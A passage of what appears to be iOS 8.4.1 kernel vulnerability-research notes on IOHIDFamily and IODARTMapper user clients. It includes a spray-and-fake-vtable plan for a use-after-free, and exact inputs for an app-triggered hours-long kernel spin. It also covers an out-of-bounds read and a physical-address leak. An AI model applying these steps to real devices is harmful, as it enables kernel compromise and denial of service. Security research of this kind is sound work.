   same interface (created HID devices; property `OSData`/`OSString` objects from
   the plist parser; or IOSurface-backed allocations).
3. Drive the deferred `release()` through the reclaimed fake vtable so the
   `+0x14` slot becomes a controlled function pointer (r0 = controlled kernel
   pointer).
4. If allocation control is insufficient, use the crash-3 NULL+0x70 path if any
   part of it is attacker-influenced.

Harnesses: `poc/hid_close.c` (single close), `poc/hid6.c` (double close),
`poc/hid_create.c` (creation), `poc/hid_fuzz.c` (descriptor variants).

## UAF follow-up: reclaim confirmed, controlled dispatch next

- `IOHIDDevice` class size is **0x7c** (ctor `0x806b0c04`, `movs r3,#0x7c`), i.e. the
  128-byte kalloc zone. `[uc+0x80]` holds the created device.
- **Reclaim works.** create → close → immediately spray 6000 `IOSurfaceSetValue`
  CFData properties (64–112 bytes) → the deferred `release()` hits a reclaimed
  object and the kernel **survives** (HIDR DONE). Without the spray the same
  sequence always panics.
- A single 80-byte property allocation does **not** reliably take the slot:
  create → close → one property → 3 s later, panic at the same
  `0x806c20fd` site, with the bogus release pointer `0x80138000` read out of the
  freed slot. So the spray covers the slot statistically, and the value at the
  stale pointer reflects whatever reoccupies it.
- This is a controlled reallocation primitive: after `close()` the device slot is
  free; the deferred client-free later dereferences `[uc+0x80]` → vtable+0x14 and
  calls it with `r0 = object`.

### Next exploitation steps

1. Calibrate the exact reclaim allocation (size class / allocator path) so a
   *single* known object lands in the slot; test payload lengths around 60–124
   bytes via `IOSurfaceSetValue` CFData / `OSData` backing buffers.
2. If the reclaiming allocation is an `OSData`/CFData, the deferred `release()`
   decrements a refcount that is also held by the IOSurface property dictionary →
   free-while-referenced → read the property back for a kernel info leak
   (meta/vtable pointers), or drive the dictionary's later release into a
   double-free.
3. With a leak, point the fake vtable (`[slot]`) at a known kernel address whose
   `+0x14` yields a useful call target, or reclaim with a raw-byte kernel buffer
   whose first word is attacker-chosen, then drive the deferred `release()` to a
   controlled PC with `r0` = controlled pointer.
4. Alternative target: the `NULL+0x70` teardown crash (pc `0x80abddee`) if its
   pointer is influenced by the created device's properties.

Harnesses: `poc/hid_reclaim.c` (spray/suppress), `poc/hid_uaf2.c` (single-property
probe), `poc/hid_close.c`, `poc/hid6.c`, `poc/hid_create.c`, `poc/hid_fuzz.c`.

## IOHIDEventService is app-reachable (new lead, not CVE-2015-6974)

Probe from Preferences (`poc/hid_ev.c`):
- `IOServiceMatching("IOHIDEventService")` + `IOServiceOpen(type 0)` -> **open=0**
  (no entitlement rejection on 8.4.1).
- Envelope sweep sel 0..8 x scalar counts 0..2 with a 64-byte struct: only
  `sel=2, scalars=2` passed dispatch and reached the handler
  (`kr=0xE00002BC`, handler-level error).
- `IOHIDEventDriver`, `IOHIDDevice`, `IOHIDInterface`,
  `IOHIDEventServiceFastPathUserClient` did not match on this system.

This is the `IOHIDEventServiceUserClient` path, distinct from the resource
client covered by CVE-2015-6974 and from the FastPath client in CVE-2026-28992.
Next: map its dispatch table (class vtable at `0x806c9260` in `hid2.bin`) and
audit the `createTokenForQueue` / `getQueueForToken` index/token bounds.

---

# RESULT: IOHIDEventServiceUserClient mapped; token path is a dead end; new
# `IOHIDEvent::withBytes` bug (kernel OOB read + hours-long kernel spin;
# reachable from an app only with the sandbox bypassed — see §6)

## 1. Dispatch table recovered (hid2.bin, base 0x806ae000)

The class vtable (the pointer array that contains the method below) starts at
**0x806c8138**; 0x806c9260 from the earlier note is *not* this class's vtable.
The class overrides `externalMethod` (vtable slot 208, **0x806c10a8**): it maps
`selector <= 3` to `&sMethods[selector]` (and `target = this` when target is
NULL), then calls the superclass shim. `sMethods` is at **0x806c8520**
(20-byte `IOExternalMethodDispatch` entries):

| sel | wrapper | impl | scalars in | struct in | scalars out | struct out | method |
|---|---|---|---|---|---|---|---|
| 0 | `0x806c0f6c` | `0x806c11e8` | 1 | 0 | 0 | 0 | `_open(options)` |
| 1 | `0x806c0f78` | `0x806c1264` | 1 | 0 | 0 | 0 | `_close()` |
| 2 | `0x806c0f80` | `0x806c1284` | 2 | var | 0 | var | `_copyEvent(type, matching, options)` |
| 3 | `0x806c100c` | `0x806c1298` | 3 | 0 | 0 | 0 | `_setElementValue(usagePage, usage, value)` |

Object layout (ctor `0x806c0eb8`, size **0x88**): `[this+0x78]` = `_owner`
(the `IOHIDEventService`), `[this+0x7c]` = `_queue` (an `IOHIDEventServiceQueue`),
`[this+0x80]` = `_options`. The four wrappers are thin vtable tail-calls into the
service: `_open` → `[owner+0x3b4](this, options, NULL, callback)`,
`_close` → `[owner+0x174](this, options)`,
`_copyEvent` → `[owner+0x3c4](type, inEvent, options)`,
`_setElementValue` → `[owner+0x374](usagePage, usage, value)`.
`eventServiceCallback` is `0x806c123c` and does
`_queue->enqueueEvent(event)` (`[queue vtable+0x58]`) after checking
`_queue->getState()` and `_queue != __fakeQueue.queue`.

This is an exact match for Apple's open-source
`IOHIDFamily/IOHIDEventServiceUserClient.cpp` (tag `IOHIDFamily-701.60.2`) —
same `sMethods`, same `_open/_close/_copyEvent/_setElementValue`. So the earlier
"sel 2 with 2 scalars + variable struct reaches the handler" observation is
`_copyEvent`, and the `0xE00002BC` it returned is `_copyEvent`'s initial
`kIOReturnError`, returned whenever `IOHIDEventService::copyEvent()` yields NULL.

## 2. `createTokenForQueue` / `getQueueForToken` are in a different class and
## are not reachable from an app on 8.4.1

The strings at `0x806c441b` / `0x806c4465` belong to **`IOHIDLibUserClient`**
(17 external methods; the `externalMethod` dispatch wrapper is at 0x806af878,
`sMethods` at **0x806c56e0** — it bounds-checks `index <= 0x10` and computes
`table + index*20`, exactly the open-source `IOHIDLibUserClient::sMethods`):

| sel | method | impl |
|---|---|---|
| 0 | `deviceIsValid` | `0x806af00c` |
| 1 | `open` | `0x806af02c` |
| 2 | `close` | `0x806af034` |
| 3 | `createQueue(flags, depth)` | `0x806af040` → `0x806affa0` → `createTokenForQueue` |
| 4 | `disposeQueue` | `0x806af054` |
| 5 | `addElementToQueue` | `0x806af070` |
| 6 | `removeElementFromQueue` | `0x806af098` |
| 7 | `queueHasElement` | `0x806af0bc` |
| 8/9 | `startQueue`/`stopQueue` | `0x806af0e0`, `0x806af104` |
| 10/11 | `updateElementValues`/`postElementValues` | `0x806af128`, `0x806af134` |
| 12/13 | `getReport`/`setReport` | `0x806af140`, `0x806af22c` |
| 14 | `getElementCount` | `0x806af314` |
| 15 | `getElements` | `0x806af320` |
| 16 | `setQueueAsyncPort` | `0x806af348` |

`createTokenForQueue` (`0x806afff8`) and `getQueueForToken` (`0x806af8f8`):

- `getQueueForToken`: `if (token < 200) { IOLog(...); return NULL; }`
  then `OSDynamicCast(IOHIDEventQueue, fQueueMap->getObject(token - 200))`.
  `OSArray::getObject()` is bounds-checked (returns NULL for index >= count).
  The binary matches: `cmp r1,#0xc8 / blo` → log, else `fQueueMap->getObject(token-200)`
  through `[fQueueMap vtable+0x88]`, then `safeMetaCast(..., IOHIDEventQueue::meta)`.
- `createTokenForQueue`: scans `index` from 0 while
  `OSDynamicCast(IOHIDEventQueue, fQueueMap->getObject(index))` is non-NULL,
  refuses `index >= UINT_MAX-200` (`cmn r4,#0xca; bhi` in the binary), then
  `fQueueMap->setObject(index, queue)` and returns `index + 200`.
- `removeQueueFromMap` replaces the slot with `kOSBooleanFalse`, so disposed
  queues are released and a stale token maps to NULL via `OSDynamicCast`.
  `disposeQueue` calls `fNub->stopEventDelivery(queue)` *before* the removal.
  No OOB, no UAF, no refcount bug in this code.

**Reachability:** `IOHIDLibUserClient` is only instantiated by
`IOHIDDevice::newUserClient` (`"IOHIDDevice::newUserClient called on an inactive
device"`). On this device `IOServiceMatching` finds **no** `IOHIDDevice`,
`IOHIDEventDriver`, `IOHIDInterface`, `IOHIDUserDevice`, `IOHIDEventSystem` or
`IOHIDSystem` service. The only HID services are `IOHIDResource` (its own
`IOHIDResourceDeviceUserClient`, the CVE-2015-6974 class) and **84**
`IOHIDEventService` instances, all of which use the 4-selector
`IOHIDEventServiceUserClient`:

```
AppleMobsiTmpSADC (6: PMGR SOC die temp), AppleSCCTempSensor (2: DVFM SCC0/1),
AppleNANDTemperatureSensor, AppleARMPMUTempSensor (PMU ldo*/buck*/chg/vcenter...),
AppleARMPMUPowerSensor (PMU vcc_main/ich/vbat/vbus/ldo1..5/adc_in7...),
AppleTSL2581 (ambient light), AppleAP3DSH (accelerometer),
AppleAKM8963 (compass), AppleM68Buttons, AppleCS42L65Mikey, AppleAP3GDL, ...
```

⇒ **The token path cannot be reached from a sandboxed app on iOS 8.4.1.** The
strings were a red herring: they live in a user-client class whose service does
not exist on this system, and its index/token arithmetic is bounds-checked anyway.

## 3. What the client actually does (dynamic, Preferences, no entitlements)

- All 84 `IOHIDEventService` instances open with `IOServiceOpen(type 0)`; `sel0`
  (`open`) returns 0 for **any** options value (0, 1, `0xffffffff`, `0x80000000`).
- `sel2` with a valid 0x1c-byte `IOHIDSystemQueueElement` header + one event:
  each sensor's `copyEvent(type)` ignores the attacker "matching" event and
  returns a freshly built event of its own type:
  temperature → 48 B (type 15), PMU power → 60 B (type 25),
  ambient light → 68 B (type 12), accelerometer → 68 B (type 13),
  M68 buttons → 52 B (on type 8).
- 18,144 `copyEvent` calls (84 services × 27 type values incl. `0xffffffff` ×
  8 struct sizes) → 740 successes, **no panic, no anomaly**. No returned event
  ever contains the attacker-supplied timestamp/senderID/options bytes, so the
  parsed input event is always dropped (no reflection).
- `IOConnectMapMemory(conn, type)` succeeds for **every** type (0..3) and maps
  the client's `IOHIDEventServiceQueue`: 0x4028 bytes,
  `{size=0x4000, head=0, tail=0}`, writable. This is by design
  (`clientMemoryForType` ignores `type` and returns `_queue->getMemoryDescriptor()`).
  It is *not* an arbitrary-write primitive: `IOSharedDataQueue::getQueueSize()`
  returns the kernel-side `_reserved->queueSize`, not the user-writable shared
  field, so tampering with the mapped header cannot move the kernel's write
  pointer (checked against xnu-2422 `IOSharedDataQueue.cpp`).
- No event was ever dispatched to the client (head==tail for 10 s after open on a
  temperature sensor), so the `IOHIDEventService::dispatchEvent` close-vs-dispatch
  race (8.4.1 iterates `_clientDict` with no lock and no retain; later versions
  add `_clientDictLock` + dictionary retain) is **not triggerable on demand**.
  `sel3` (`setElementValue`) is a no-op for every service for extreme
  usagePage/usage/value, consistent with `IOHIDEventDriver::setElementValue`
  (requires `kHIDPage_LEDs`).

## 4. NEW: `IOHIDEvent::withBytes` bounds bug on 8.4.1

`_copyEvent` runs `IOHIDEvent::withBytes(structureInput, structureInputSize)`
(`0x806bfc40`) on attacker-supplied bytes before calling `copyEvent`. The 8.4.1
code (identical to the 701.60.2 source) is:

```c
total = size - sizeof(IOHIDSystemQueueElement);            /* 0x1c */
for (index=0; index<eventCount && offset<total; index++) {
    if ((attributeLength + offset) > total) break;
    eventData = payload + attributeLength + offset;        /* payload = bytes+0x1c */
    if (eventData->type >= kIOHIDEventTypeCount) break;
    event = IOHIDEvent::withType(eventData->type);
    if (!event) continue;                                  /* (a) offset not advanced */
    bcopy(eventData, event->_data, event->_data->size);    /* (b) no fit check */
    ...
    offset += eventData->size;                             /* (c) */
}
```

**(a) unbounded loop.** `withType()` fails for `kIOHIDEventTypeZoom` (type 8,
`sizeTable[8] == 0`, so `initWithType` fails and the event is released). The
`continue` then leaves `offset` unchanged, so the loop runs until
`index == eventCount` (a fully attacker-controlled `u32`).
(Tested: `eventData->size == 0` does *not* loop — the overflow check
`(offset + size) <= offset` breaks; and 0x10000 iterations with size 0 took only
772 ticks. Only the null-event `continue` spins.) Measured on the device
(Preferences → AppleMobsiTmpSADC, `eventCount` in the header):

| eventCount | mach ticks | time |
|---|---|---|
| 0x10000 | 7,683,801 | ~0.32 s |
| 0x100000 | 79,485,951 | ~3.3 s (24 MHz timebase; syslog gap ~4 s) |

⇒ a few µs per iteration. `eventCount = 0xffffffff` spins the calling **kernel**
thread for **hours** (~2.6–4 h at the measured 2.2–3.3 us/iter) inside a single
`IOConnectCallMethod`.
The thread cannot be killed while it is in the kernel; two such calls (the A6 is
dual-core) wedge the device.

**Reachability confirmed from a real third-party app**: injected into *Fruit
Ninja Lite* (`com.halfbrick.FruitNinjaLite`, uid 501, sandboxed, no
entitlements): `IOServiceOpen(IOHIDEventService) = 0`, `sel0 = 0`, and
`sel2(type=8, eventCount=0x100000)` blocked the app for **52,957,230 mach ticks
(~2.2 s)** in the kernel and then returned `0xE00002BC`. So this is app→kernel,
not a privileged-caller path. Reproducers: `poc/hid_ev2.c`,
`poc/hid_es_dos.c`, `poc/hid_third.c`.

**(b) kernel OOB read.** The check only guarantees the event data *starts*
within the buffer; `bcopy` then reads `_data->size` bytes (max **0x5c**, type 11)
from that address. Setting `attributeLength + offset == total` puts the source
exactly at the end of the kernel IPC buffer → an OOB read of up to 0x5c bytes
into the parsed `IOHIDEvent`. Every iOS 8.4.1 `copyEvent` implementation rebuilds
its own event instead of returning the parsed one, so the bytes are not
user-observable (no info leak); the read stays inside the kmsg allocation, so it
does not fault either. Still a real out-of-bounds read.

**Evidence these are genuine defects:** Apple's later open-source revisions add
exactly these checks but 8.4.1/701.60.2 has none:
- `1035.70.7`: `if (((UInt32)(attributeLength + offset)) < attributeLength) break;`
- `1090.270.6`: `if ((total - (attributeLength + offset)) < sizeof(IOHIDEventData)) break;`,
  `if (!event) break;`, `if (eventData->size < event->_data->size) break;`

No public CVE matches this exact defect. CVE-2015-5867 ("IOHIDFamily memory
corruption", fixed in iOS 9, credited to Trend Micro) is described as code
execution, so it is presumably a different (write) path; CVE-2015-5774 is fixed
*by* 8.4.1. Treat this as an unreported robustness bug: kernel OOB read (latent)
plus a reliable app→kernel DoS.

## 4b. CVE cross-check: is this already known? (checked 2026-11-15)

**No published CVE matches this specific defect.** Evidence:

- NVD keyword sweep: `IOHIDFamily` = 24 CVEs (2014–2016 only), `IOHIDEvent` = 0,
  `IOHIDLibUserClient` = 0, `IOSharedDataQueue` = 1
  (CVE-2014-4461, queue metadata, fixed in 8.1.1). None describe an out-of-bounds
  read in event deserialization or a non-terminating parse loop.
- **The ES-UC surface does have a public CVE, but it is a different bug:**
  CVE-2016-1719 — the Google Project Zero "iOS kernel UAF" series of Jan 2016
  (6 issues: IOReportHub, **IOHIDEventService**, AppleOscar{CMA,Compass,
  Accelerometer,Gyro}; exploit-db 39359–39364), fixed in iOS 9.2.1. That is a
  use-after-free (open/close vs dispatch), not the parser. 8.4.1 is vulnerable
  to it; it was deliberately not triggered here.
- **Fix timeline in Apple's own source** (the strongest argument): the 8.4.1
  code is unchanged in `606.40.1`, `701.20.10`, `701.60.2`, `870.1.10`,
  `870.31.1` and `870.60.4` (i.e. through the 2016–2017 releases). The
  `attributeLength + offset` overflow guard first appears in `1035.1.4`
  (2017); the 32-bit defects — the `sizeof(IOHIDEventData)` fit check,
  `if (!event) break;`, `eventData->size < _data->size`, the vendor-defined
  capacity check, and the `readBytes()` underflow guard — only appear in
  `1090.200.63` / `1090.270.6` (2019–2020). So it was **not** fixed in the
  2015/2016 security updates that closed the IOHIDFamily CVEs.
- Public prior art checked: **IOHIDeous** (Siguza, Dec 2017) is macOS-only
  (`IOHIDSystem::initShmem`, IOHIDUserClient) — not this; the Project Zero set
  is UAF-only; GitHub/Sourcegraph code searches find no public reference to
  `withBytes`, the type-8 trick, or this parser.
- Adjacent CVEs that are explicitly *not* this: CVE-2015-6974 (resource client
  UAF/double-free), CVE-2015-5867 (IOHIDFamily memory corruption, iOS 9),
  CVE-2014-4461/4488/4489 (queue metadata / queue init), CVE-2016-1748
  (kernel memory-layout info), CVE-2016-4650 (heap overflow).

Residual uncertainty: CVE descriptions are vague, and a private report could in
principle have been fixed under a generic "IOHIDFamily" advisory (though the
source timeline argues against it). One search snippet referenced a document
whose TOC includes "Kernel Memory Overwrite (2): IOHIDEventServiceUserClient"
(and "(1): IODataQueue"); it could not be retrieved (not in Sourcegraph/Google
Books, search engines blocked), so it is unverified — and a "memory overwrite"
would be a different bug from this read/loop.

## 5. Side observation: sensor data readable by an unprivileged app

Any sandboxed app can open all 84 instances and read die/NAND/PMU temperatures,
PMU rail voltages, ambient light, accelerometer, compass and button events
through `copyEvent` — no entitlement, no user prompt. Privacy/info-exposure
issue, not memory corruption; not investigated further.

## 6. Harnesses

- `poc/hid_ev.c` — first dispatch probe (sel 0..8 × scalar counts).
- `poc/hid_ev2.c` — exact envelopes + queue mapping + first parser probes
  (**the DoS reproducer**).
- `poc/hid_ev3.c` — temperature copyEvent with large output, size bisect.
- `poc/hid_ev4.c` — poll the mapped queue for dispatched events.
- `poc/hid_ev5.c` — extreme open options / copyEvent scalars.
- `poc/hid_enum.c` — enumerate all 84 instances, per-type copyEvent.
- `poc/hid_fuzz_es.c` — 18,144-call copyEvent sweep.
- `poc/hid_reflect.c` — checks whether any service reflects the matching event.
- `poc/hid_es_dos.c` — **minimal DoS reproducer** (one `sel2` call; build with
  `-DSAFE_DEMO` for the ~3.3 s version instead of `eventCount=0xffffffff`).
- `poc/hid_third.c` — same check injected into Fruit Ninja Lite (uid 501),
  proving third-party-app reachability.

## 7. Status

Device left clean (test dylibs/plists removed, `sync`ed; the two Preferences
crash logs caused by early harness bugs were deleted). No kernel panics were
produced by this lead.

---

## 4c. "Full-in" follow-up on the ES-UC surface (2026-11-15)

After the cross-check above I kept going on the same client. Everything below is
negative except where noted; the goal was to find a write/leak on the actual
app-reachable methods.

### `withBytes` has exactly one caller
`IOHIDEvent::withBytes` is called only from
`IOHIDEventServiceUserClient::_copyEvent` (`IOHIDEventServiceUserClient.cpp:322`).
There is no other kernel path that parses user bytes into an `IOHIDEvent`, so the
OOB read can only ever influence the event handed to `copyEvent()`.

### `_copyEvent` output side is length-checked (no overflow)
The same wrapper also serialises the event that `owner->copyEvent()` returns
(`0x806c0fb6`-`0x806c0fe0`): `len = event->vtable[0x6c]()`; `if (len >
args->structureOutputSize) return kIOReturnError;` else
`event->vtable[0x70](args->structureOutput, len)` and
`args->structureOutputSize = len`. The caller cannot make the kernel write past
the buffer it supplied, so the only defect on this selector is the input-side
`withBytes` one.

### No service reflects the matching event (two sweeps)
- 84 services × types 0..0x22, magic header values in the matching event:
  **0 hits** in the returned event (`poc/hid_reflect.c`).
- 84 services × same types, magic **data-area** words (0x41414141+):
  **0 reflectors** (`poc/hid_refl2.c`).
So no `copyEvent` implementation copies header *or* type-specific data fields out
of the attacker event. The `withBytes` OOB read stays inside the kernel and is
not user-observable (no info leak).

### Deep-plist / `OSUnserializeXML` is depth-bounded, not stack-overflowable
`IOConnectSetCFProperties` → `IOHIDEventServiceUserClient::setProperties` →
`_owner->setProperties` parses the client's XML plist in the kernel
(`is_io_connect_set_properties` → `OSUnserializeXML`). Probing a dict root with
nested arrays (`poc/hid_xml.c`, raw `io_connect_set_properties`, NUL included):

| nesting depth | result |
|---|---|
| 0, 8, 50 | `res = 0` (parse + setProperties OK) |
| 200, 600, 1200, 2400, 4000 | `res = 0xE00002C2` (parse rejected) |

So the XML parser's stack limit rejects >~100 nesting levels *before* any
recursive object destruction — no kernel stack overflow. (Note: the buffer must
be NUL-terminated; the `(buffer,size)` overload ignores `size`.)

### Notification port: no UAF could be produced
`IOHIDEventServiceUserClient::registerNotificationPort` forwards to
`IODataQueue::setNotificationPort`, which stores the raw `ipc_port_t` in a
kernel-side `notifyMsg`. A live-port control with a "full" queue receives
notifications (~80/s from the accelerometer), so the trigger works. After
freeing the port and dropping all our rights, 192 freshly-allocated ports failed
to reclaim the slot and **no notification ever arrived on any of them** — i.e.
the ipc_port object did not become free; the kernel/kmsg holds a send reference
on it (consistent with `IOHIDLibUserClient` releasing `fWakePort` explicitly,
while `IODataQueue::free()` never releases `notifyMsg`'s port). No dangling-port
UAF, and no panic. (Reproducers: `poc/hid_portuaf2.c`, `hid_portuaf3.c`.)

### Sensor dispatch is continuous and unprivileged
Polling every ES client queue for ~0.9 s each (`poc/hid_poll.c`):
**AppleAP3DSH** (accelerometer) delivered **3096 bytes** of events, **AppleTSL2581**
(ambient light) **288 bytes** — continuously, to any sandboxed client that opens
the service and maps the queue. That is live motion/light telemetry (privacy
issue) and also makes the dispatch/close race (CVE-2016-1719) trivially
triggerable; it is *not* a new bug and was not triggered here.

### Concurrency stress on the ungated methods
4 threads of concurrent `sel2` (`copyEvent` with attacker structureInput) plus
port churn ran cleanly; no kernel crash. (A SIGSEGV seen during an
`IOConnectMapMemory` map/touch/munmap churn loop was a harness artifact —
`IOConnectMapMemory` churn — not a kernel fault; no panic log was produced.)

### Bottom line for this surface
The ES-UC is a thin, ungated shim; its own code has no write primitive and no
leak. The only memory-safety defect reachable through it on 8.4.1 is the
`withBytes` one (§4): a bounded kernel OOB **read** that is not observable, plus
an unbounded kernel **loop** (hours-long spin). Everything else in §2–§3 is
bounds-checked or by-design. A write, if any, would have to come from one of the
84 proprietary sensor drivers' `setProperties`/`copyEvent` implementations,
which would require reversing those kexts (not done here).

---

## 4d. Sensor-driver RE (follow-up, 2026-11-15)

Goal: find a write/leak in the user-reachable methods of the driver behind each
`IOHIDEventService`. Method: locate each kext by its per-kext Mach-O header in
`__PRELINK_TEXT`, find the class vtable (slot +0x3c4 = `copyEvent`,
+0xac = `setProperties`, calibrated against IOHIDFamily's `open`/`close` slots
+0x3b4/+0x174), then read the override.

Kext / class map (from the prelink XML + Mach-O headers):

| class | kext | setProperties | copyEvent |
|---|---|---|---|
| AppleAP3DSH / BMA282 / AP2DH (+ base `AppleEmbeddedI2CNewAccelerometer`) | `com.apple.driver.AppleEmbeddedNewAccelerometer` @0x80d21000 | 0x80d23c98 (kext) | 0x80d23978 (kext) |
| AppleM68Buttons | `com.apple.driver.AppleM68Buttons` @0x80db9000 | 0x80dbb8a8 (kext) | 0x80dbad4c (kext) |
| AppleTSL2581 | `AppleEmbeddedLightSensor` @0x806d4000 | 0x806d55ac (kext) | 0x806d58dc (kext) |
| AppleAKM8963 | @0x80ee0000 | 0x80ee17c0 (kext) | inherited (NULL) |
| AppleAP3GDL | @0x80b8b000 | 0x80b8bd9c (kext) | inherited |
| AppleARMPMUPowerSensor / TempSensor / MobsiTmpSADC / SCCTempSensor | @0x80cf6000 | inherited | 0x80cf84ec / 0x80cf8ac0 / 0x80cf8ce0 / 0x80cf9ff0 / 0x80cfbfc8 / 0x80cfc5a0 |
| AppleCS42L65Mikey | @0x80c96000 | inherited | inherited |

Findings:

- **Accelerometer** (`copyEvent` 0x80d23978): only accepts type 13, runs a gated
  action (0x80d239c8) that reads the sensor FIFO and builds the event; **the
  `matching` and `options` arguments are never touched**. `setProperties`
  (0x80d23c98 → gated 0x80d23cc0) casts the dict, then `safeMetaCast`s every value
  to OSNumber/OSBoolean before calling `unsigned32BitValue`; ReportInterval is
  clamped to >=2500; ThresholdX/ThresholdPeriod go to a hardware config call.
  No type confusion, no length/index arithmetic.
- **Buttons** (`copyEvent` 0x80dbad4c): the *only* driver that consumes the
  attacker event: it calls `matching->getIntegerValue(0x30000)` and
  `(0x30001)` (keyboard usage page/usage), maps the pair through a fixed
  compare-chain (0x80dbac50), then linearly searches its own cookie array
  (`[this+0x108]` count, `[this+0x10c]` array) and returns NULL if absent.
  Bounded; the field type check inside `getIntegerValue` (0x806bec4c) keeps the
  reads inside the parsed event's data. `setProperties` (0x80dbb8a8) iterates a
  container by its own `getCount()`.
- **ALS** (`setProperties` gated action 0x806d55ec): cast dict, cast one value,
  store, validate (<7). Defensive.
- **PMU** copyEvents: read their own sensor state/arrays, ignore `matching`
  (only forward it to a fallback). Defensive.
- **The in-kernel plist parser is also reachable from a real third-party app**
  (Fruit Ninja, uid 501, no entitlements): raw `io_connect_set_properties`
  returns `res=0` for valid dicts. 56 structured cases (root types, ID/IDREF
  incl. self-reference, duplicate keys, 60 KB strings/data, nesting 60..200,
  malformed) produced **no crash**; >~190 nesting is rejected by the parser.

Also re-checked and **ruled out** a promising-looking lead: after
`IOServiceClose` the user mapping of the queue is unmapped *synchronously*
(verified with `mach_vm_read_overwrite`; the earlier "page reuse" observation
was a userland VA reuse artifact). `IOConnectMapMemory` + close is not a UAF.

**Conclusion of the driver RE:** the app-reachable sensor drivers validate
property types and ignore/lookup-only the attacker event; no memory-safety bug
was found. The only memory-safety defect reachable through the app-facing HID
surface on 8.4.1 remains `IOHIDEvent::withBytes` (§4).

---

## 5. NEW: unprivileged IODARTMapper client leaks the ISP DART's
##    IOVA -> physical translation table, 2026-11-15

This is a different user client from IOHID, found while pivoting.

**Interface.** `IOServiceMatching("IODARTMapper")` returns three services:
`mapper-isp`, `mapper-jpeg`, `mapper-scaler`. `IOServiceOpen(..., type 0)`
succeeds from a *sandboxed third-party app* (Fruit Ninja Lite, uid 501, no
entitlements). The user client is `IODARTMapperClient`; its `externalMethod`
is at **0x80546cc8** (vtable 0x8054a288, slot 208). It accepts only selectors
**10..14** (`sub r0, r1, #0xa; cmp #4; bhi unsupported`; TBB table at
0x80546ce6, entries `03 10 87 a3 b3`).

| sel | branch | behaviour |
|---|---|---|
| 10 | 0x80546cec | `provider->vtable[0x378]`: writes a 0x58-byte mapper info struct (ASCII name, e.g. `mapper-isp`) |
| 11 | 0x80546d06 | `getMappings`: iterates the mapper's VMSpace page range and writes 8-byte `{u32 iova_offset, u32 physical_addr}` entries, then a zero terminator |
| 12 | 0x80546df4 | `copyCacheInfo(count, buf)` (`provider->vtable[0x37c]`): writes a fixed 0x24-byte info struct, same contents for every buffer size; no addresses |
| 13 | 0x80546e2c | `provider->vtable[0x384]`: fixed 0x148-byte struct; rejected unless `structureOutputSize >= 0x148` |
| 14 | 0x80546e4c | `provider->vtable[0x380]`: array of 0x38-byte records; honours the requested count |

Selector 11's buffer/count come from `IODARTMapperClient::_mapClientBuffer`
(0x80546bcc): count = `structureOutputSize / 8` (or descriptor size / 8), so
the caller fully controls how many entries it is willing to receive.

**Why it was missed before, and the real gate.** The failure at 4096 bytes is
**not** an OOL/descriptor issue. `getMappings` returns
`kIOReturnNoSpace` (0xE00002DB) unless the buffer can hold the mapper's
*entire* page range plus a terminator. On this boot that range is 544 pages
(543 translatable + 1 zero entry + terminator), so the exact minimum is
**4360 bytes = 545 slots**: 4352 fails, 4360 succeeds; 4 KiB fails, 8 KiB
works. Bisected empirically (poc `dart_sz.c`).

**Leak (mapper-isp).** 543 entries, offsets 0x1000, 0x2000, … (IOVA / device
offsets, one page each) and physical addresses spanning
**0x82587000 – 0xa12b3000** (page-aligned, DRAM window for the 1 GiB device),
e.g.:

```
[00] off=00001000 addr=82638000   [01] off=00002000 addr=82679000
[02] off=00003000 addr=8263a000   [03] off=00004000 addr=8261b000
...                               [19] off=00014000 addr=825eb000
```

The second word is a **physical** address, not a kernel virtual one. The loop
at 0x80546d8e computes `offset = pagesize * index` and calls
`provider->vtable[0x35c](provider, offset)`. That handler (0x80544f44) does:

```
index  = offset / self->pagesize          ; udiv
entry  = self->vmspace->vtable[0x4c](index, &a, &b)
if (entry) entry->vtable[0x3c](index, &ppnum, &valid)
phys   = self->pagesize * ppnum           ; mul r5, r1, r0
return {phys, 0}                          ; addr64_t in r0:r1
```

i.e. it resolves the IOVA to a `ppnum_t` and scales it by the page size - a
genuine physical address. Both-zero translations are skipped. (The kext's
debug strings name `IODARTMapperClient::getMappings`,
`IODARTMapper::copyCacheInfo`, `IODARTVMSpace::getTranslation`.) Values are
stable within a boot.
`mapper-jpeg` sel 11 fails; `mapper-scaler` returns an empty table.

**Impact.** Any sandboxed app can read the ISP DART's IOVA→physical table: 543
page-aligned physical addresses plus their device offsets. That discloses
physical DRAM layout for camera/ISP buffers (and, by inference, where large
contiguous allocations live). It is an information disclosure, not a write.
The mapper's own `_mapClientBuffer` only maps the caller's output buffer; no
selector takes an IOVA to map or a physical address to DMA, so this alone does
not give read/write. Chaining it to a programmable DMA engine (the
Scaler/JPEG user clients are also openable) is the plausible next step, but is
not demonstrated here. No entitlement or `task_pid` check is performed.

**Reachability, now settled (§6).** The stock 8.4.1 app profile lists the
allowed user-client classes explicitly; `IODARTMapperClient` is **not** on the
list. So on a stock sandboxed app this `IOServiceOpen` is denied by the
sandbox (the DART driver itself has no entitlement check — the sandbox is the
only gate). The leak is reachable on a jailbroken/unsandboxed device or after
a sandbox escape, not from a stock app. Same for the §4 HID bug
(`IOHIDEventServiceUserClient` is also absent from the list).

**Handler audit (is there a write primitive hiding in 10..14?).** The provider
vtable is the 256-slot all-kext table at 0x805498d8. Checked each handler:

| sel | handler | behaviour |
|---|---|---|
| 10 | 0x805453f1 | `memcpy(dst, info, 0x20)` + fixed fields up to +0x54 = exactly 0x58; client requires `structureOutputSize == 0x58` |
| 11 | 0x80546d06 | read-only: `offset = pagesize*i`, `phys = provider->mapAddr(offset)`, writes pairs + terminator |
| 12 | 0x80545491 | delegates to `[self+0x70]->vtable[0x54](count, buf)`; writes 0x24-byte struct |
| 13 | 0x805455c9 | `memcpy(dst, self+0x144, 0x148)` - fixed size, client requires `size >= 0x148` |
| 14 | 0x805454cd | loop writes `count` records of 0x38; loop bound is the caller's count (`cmp sl, r5; bhs` before each store) |

No handler uses an attacker-controlled length, index or address, and no
selector takes an IOVA/address to map. So there is no overflow or map-arbitrary
primitive here; the finding really is read-only.

I could not find public documentation of this: NVD has no IODART/DART entry
matching it. Treat it as a newly found info leak on 8.4.1 (reported here
regardless of whether Apple later hardened it); the earlier notes in this
report mislabelled selectors 11/12/14.

**Reproducers:** `poc/dart_final.c` (per-mapper name/count/range; the run that
produced the numbers above), `poc/dart_sz.c` (buffer-size bisection proving the
capacity rule), `poc/dart_leak.c`, `poc/dart_enum.c` (all mappers, third-party
run).

---

## 4e. Remaining sensor-driver overrides (2026-11-15)

Finished the driver pass: `AppleAP3GDL` `setProperties` (0x80b8bd9c) and the
compass `setProperties` (0x80ee17c0 → gated 0x80ee1804) use the same idiom as
